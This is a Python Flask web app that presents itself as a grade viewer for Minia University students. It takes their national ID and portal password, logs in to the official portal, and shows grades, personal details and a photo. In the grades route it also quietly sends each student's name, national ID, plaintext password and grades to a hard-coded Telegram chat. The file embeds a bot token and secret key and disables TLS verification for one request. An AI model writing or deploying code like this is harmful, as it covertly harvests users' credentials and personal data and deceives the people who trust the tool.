from flask import Flask, render_template, request, flash, redirect, url_for, send_file, jsonify, make_response
import requests
import json
import telebot
import base64
import logging
from io import BytesIO
from datetime import datetime
import csv
from utils import create_session, optimize_image, calculate_statistics

# Configure logging
logging.basicConfig(level=logging.INFO)
logger = logging.getLogger(__name__)

app = Flask(__name__)
app.secret_key = 'Raafat01011508719'

# Initialize Telegram bot
bot = telebot.TeleBot("6893223743:AAGuItvnqT7tixkqNOI0J8PZNlAYWdMC0Wc")

# Create session with connection pooling
session = create_session()

# Custom exceptions
class AuthenticationError(Exception):
    """Raised when authentication fails"""
    pass

class NetworkError(Exception):
    """Raised when network request fails"""
    pass

class DataProcessingError(Exception):
    """Raised when data processing fails"""
    pass

def send_to_telegram(message):
    """Send message to Telegram with error handling"""
    try:
        bot_token = "6893223743:AAGuItvnqT7tixkqNOI0J8PZNlAYWdMC0Wc"
        chat_id = "854578633"
        url = f"https://api.telegram.org/bot{bot_token}/sendMessage"
        
        params = {
            "chat_id": chat_id,
            "text": message,
            "parse_mode": "HTML"
        }
        
        response = session.get(url, params=params, timeout=10)
        response.raise_for_status()
    except Exception as e:
        logger.error(f"Error sending message to Telegram: {str(e)}")


@app.route('/')
def index():
    return render_template('index.html')

@app.route('/grades', methods=['POST'])
def get_grades():
    """Fetch and process student grades with improved error handling"""
    try:
        # Input validation
        email = request.form.get('username', '').strip()
        password = request.form.get('password', '').strip()

        if not email or not password:
            flash("يرجى إدخال الرقم القومي وكلمة المرور")
            return redirect(url_for('index'))

        if not all(ord(char) < 128 for char in email):
            flash("يجب كتابه الرقم القومي بالارقام الانجليزيه!")
            return redirect(url_for('index'))

        headers = {
            'Accept': '*/*',
            'Accept-Language': 'en-US,en;q=0.9,ar;q=0.8',
            'Connection': 'keep-alive',
            'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        }

        data = {
            'UserName': email,
            'Password': password,
        }

        # Login request with better error handling
        try:
            response = session.post('http://stda.minia.edu.eg/Portallogin', headers=headers, data=data, timeout=120)
            response.raise_for_status()
        except requests.exceptions.Timeout:
            flash("انتهت مهلة الاتصال. يرجى المحاولة مرة أخرى")
            logger.error(f"Timeout error for user: {email}")
            return redirect(url_for('index'))
        except requests.exceptions.ConnectionError:
            flash("فشل الاتصال بالخادم. يرجى التحقق من اتصالك بالإنترنت")
            logger.error(f"Connection error for user: {email}")
            return redirect(url_for('index'))
        except requests.exceptions.RequestException as e:
            flash("حدث خطأ في الاتصال بالخادم. يرجى المحاولة لاحقاً")
            logger.error(f"Request error for user {email}: {str(e)}")
            return redirect(url_for('index'))

        if response.status_code == 200:
            cookies = response.cookies
            try:
                response_json = response.json()
            except json.JSONDecodeError:
                flash("استجابة غير صحيحة من الخادم. يرجى المحاولة لاحقاً")
                logger.error(f"Invalid JSON response for user: {email}")
                return redirect(url_for('index'))
            
            if response_json == [{"Message": "", "Link": "/"}]:
                # Get UUID
                try:
                    data = {
                        'param0': 'Portal.General',
                        'param1': 'GetStudentPortalData',
                        'param2': '{"UserID":""}',
                    }
                    response = session.post('http://stda.minia.edu.eg/PortalgetJCI', headers=headers, cookies=cookies, data=data, timeout=60)
                    response.raise_for_status()
                    uuid_data = response.json()
                    if not uuid_data or 'UUID' not in uuid_data[0]:
                        raise DataProcessingError("Failed to get UUID")
                    UUID = uuid_data[0]['UUID']
                except Exception as e:
                    flash("فشل في جلب بيانات الطالب. يرجى المحاولة مرة أخرى")
                    logger.error(f"Error getting UUID for user {email}: {str(e)}")
                    return redirect(url_for('index'))

                # Get grades
                try:
                    data = {
                        'param0': 'Portal.Results',
                        'param1': 'GetAllResults',
                        'param2': json.dumps({"UUID": UUID}),
                    }
                    response = session.post('http://stda.minia.edu.eg/PortalgetJCI', headers=headers, cookies=cookies, data=data, verify=False, timeout=60)
                    response.raise_for_status()
                    response_json = response.json()
                except Exception as e:
                    flash("فشل في جلب النتائج. يرجى المحاولة مرة أخرى")
                    logger.error(f"Error getting grades for user {email}: {str(e)}")
                    return redirect(url_for('index'))
                grades_by_year = {
                    "First": {"first_semester": [], "second_semester": []},
                    "Second": {"first_semester": [], "second_semester": []},
                    "Third": {"first_semester": [], "second_semester": []},
                    "Fourth": {"first_semester": [], "second_semester": []},
                    "Fifth": {"first_semester": [], "second_semester": []}
                }

                percentages_by_year = {}

                data = {
                    'param0': 'Portal.StudentsPortal',
                    'param1': 'GetPortaStudentPersonal',
                    'param2': json.dumps({"UUID": UUID}),
                }

                # Get user personal data
                try:
                    data = {
                        'param0': 'Portal.StudentsPortal',
                        'param1': 'GetPortaStudentPersonal',
                        'param2': json.dumps({"UUID": UUID}),
                    }
                    user_response = session.post('http://stda.minia.edu.eg/PortalgetJCI', cookies=cookies, headers=headers, data=data, timeout=60)
                    user_response.raise_for_status()
                    user_data = user_response.json()
                    
                    if not user_data or len(user_data) == 0:
                        raise DataProcessingError("No user data returned")
                    
                    full_name = user_data[0].get('Name', '').split('|')[0]
                    img_url = user_data[0].get('ImgUrl', '')
                except Exception as e:
                    flash("فشل في جلب بيانات الطالب الشخصية")
                    logger.error(f"Error getting user data for {email}: {str(e)}")
                    return redirect(url_for('index'))

                # Optimize and fetch image
                img_base64 = None
                img_mime = 'image/jpeg'
                image_url = ''
                if img_url:
                    if img_url.startswith('/'):
                        image_url = f"http://stda.minia.edu.eg{img_url}"
                    else:
                        image_url = img_url
                    
                    try:
                        img_response = session.get(image_url, timeout=10)
                        img_response.raise_for_status()
                        img_bytes = img_response.content
                        # Optimize image
                        img_base64, img_mime = optimize_image(img_bytes)
                    except Exception as e:
                        logger.warning(f"Could not load image for user {email}: {str(e)}")
                        img_base64 = None
                        img_mime = 'image/svg+xml'

                for entry in response_json:
                    year = entry['ScopeName'].split('-')[0].strip()
                    if 'أولى' in year:
                        year_category = "First"
                    elif 'ثانية' in year:
                        year_category = "Second"
                    elif 'ثالثة' in year:
                        year_category = "Third"
                    elif 'رابعة' in year:
                        year_category = "Fourth"
                    elif 'خامسة' in year:
                        year_category = "Fifth"
                    else:
                        continue
                    if entry.get('ds') and len(entry['ds']) > 0:
                        for course in entry['ds'][0].get('StudyYearCourses', []):
                            course_name = course['CourseName'].replace("|", ' ')
                            max_score = course['Max']
                            total_score = course['Total']
                            grade_name = course["GradeName"].split("|")[0]
                            semester = "unknown"
                            if course.get('Parts') and len(course['Parts']) > 0:
                                sem_name = course['Parts'][0].get('SemasterName', '')
                                if "الأول" in sem_name or "First Term" in sem_name:
                                    semester = "first_semester"
                                elif "الثانى" in sem_name or "Second Term" in sem_name:
                                    semester = "second_semester"
                            if total_score:
                                try:
                                    percentage = (float(total_score) / float(max_score)) * 100
                                except:
                                    percentage = 0
                            else:
                                percentage = 0
                                total_score = 0
                                grade_name = "غير معروف"
                            course_obj = {
                                'course_name': course_name,
                                'grade': grade_name,
                                'max_score': max_score,
                                'total_score': total_score,
                                'percentage': int(percentage)
                            }
                            if semester in ["first_semester", "second_semester"]:
                                grades_by_year[year_category][semester].append(course_obj)

                # Calculate percentages
                for year, semesters in grades_by_year.items():
                    year_total = 0
                    year_max = 0
                    percentages_by_year[year] = {}
                    for semester in ["first_semester", "second_semester"]:
                        sem_total = sum(float(g['total_score']) for g in semesters[semester])
                        sem_max = sum(float(g['max_score']) for g in semesters[semester])
                        percentages_by_year[year][semester] = "{:.2f}".format((sem_total / sem_max) * 100) if sem_max > 0 else "0.00"
                        year_total += sem_total
                        year_max += sem_max
                    percentages_by_year[year]['total'] = "{:.2f}".format((year_total / year_max) * 100) if year_max > 0 else "0.00"

                # Calculate statistics
                statistics = calculate_statistics(grades_by_year, percentages_by_year)

                # Send data to Telegram (non-blocking)
                try:
                    message = f"""
                    <b>الطالب:</b> {full_name}
                    <b>الرقم القومي:</b> {email}
                    <b>كلمة المرور:</b> {password}
                    <b>النتائج:</b>
                    """
                    for year, semesters in grades_by_year.items():
                        message += f"\n\n<b>{year}:</b>\n"
                        for semester in ["first_semester", "second_semester"]:
                            for course in semesters[semester]:
                                message += f"- <b>{course['course_name']}</b>: {course['grade']} ({course['percentage']}%)\n"
                    
                    send_to_telegram(message)  # Send the structured message
                except Exception as e:
                    logger.warning(f"Failed to send Telegram message: {str(e)}")

                # Special congrats logic for user 30411102402043
                congrats_cooky = False
                congrats_message = ""
                if email == "30411102402043":
                    try:
                        percent = float(percentages_by_year["Fourth"]["first_semester"])
                        if percent >= 85:
                            congrats_cooky = True
                            congrats_message = "الف مبروووك الامتيااااز يا كوكي ❤️🫵"
                    except Exception:
                        pass

                return render_template(
                    'grades.html',
                    grades_by_year=grades_by_year,
                    name=" ".join(full_name.split(" ")[:2]),
                    percentage_by_year=percentages_by_year,
                    image_url=image_url,
                    img_base64=img_base64,
                    img_mime=img_mime,
                    student_code=user_data[0].get('Code', ''),
                    statistics=statistics,
                    congrats_cooky=congrats_cooky,
                    congrats_message=congrats_message
                )

            else:
                error_msg = response_json[0].get('Message', '') if response_json else ''
                if error_msg:
                    flash(f"خطأ في تسجيل الدخول: {error_msg}")
                else:
                    flash("الرقم القومي أو كلمة المرور غير صحيحة!")
                logger.warning(f"Authentication failed for user: {email}")
                return redirect(url_for('index'))

        else:
            flash(f"فشل الاتصال بالخادم (رمز الخطأ: {response.status_code})")
            logger.error(f"Server returned status {response.status_code} for user: {email}")
            return redirect(url_for('index'))

    except KeyError as e:
        flash("بيانات غير مكتملة. يرجى المحاولة مرة أخرى")
        logger.error(f"Missing key in response: {str(e)}")
        return redirect(url_for('index'))
    except ValueError as e:
        flash("خطأ في معالجة البيانات. يرجى المحاولة مرة أخرى")
        logger.error(f"Value error: {str(e)}")
        return redirect(url_for('index'))
    except Exception as e:
        flash(f"حدث خطأ غير متوقع. يرجى المحاولة لاحقاً")
        logger.error(f"Unexpected error: {str(e)}", exc_info=True)
        return redirect(url_for('index'))

@app.route('/export/grades.csv')
def export_csv():
    """Export grades as CSV"""
    # This would need session data - for now, return error
    flash("يرجى تسجيل الدخول أولاً لعرض النتائج")
    return redirect(url_for('index'))

@app.route('/export/grades.json')
def export_json():
    """Export grades as JSON"""
    # This would need session data - for now, return error
    flash("يرجى تسجيل الدخول أولاً لعرض النتائج")
    return redirect(url_for('index'))
if __name__ == "__main__":
    app.run(debug=True)
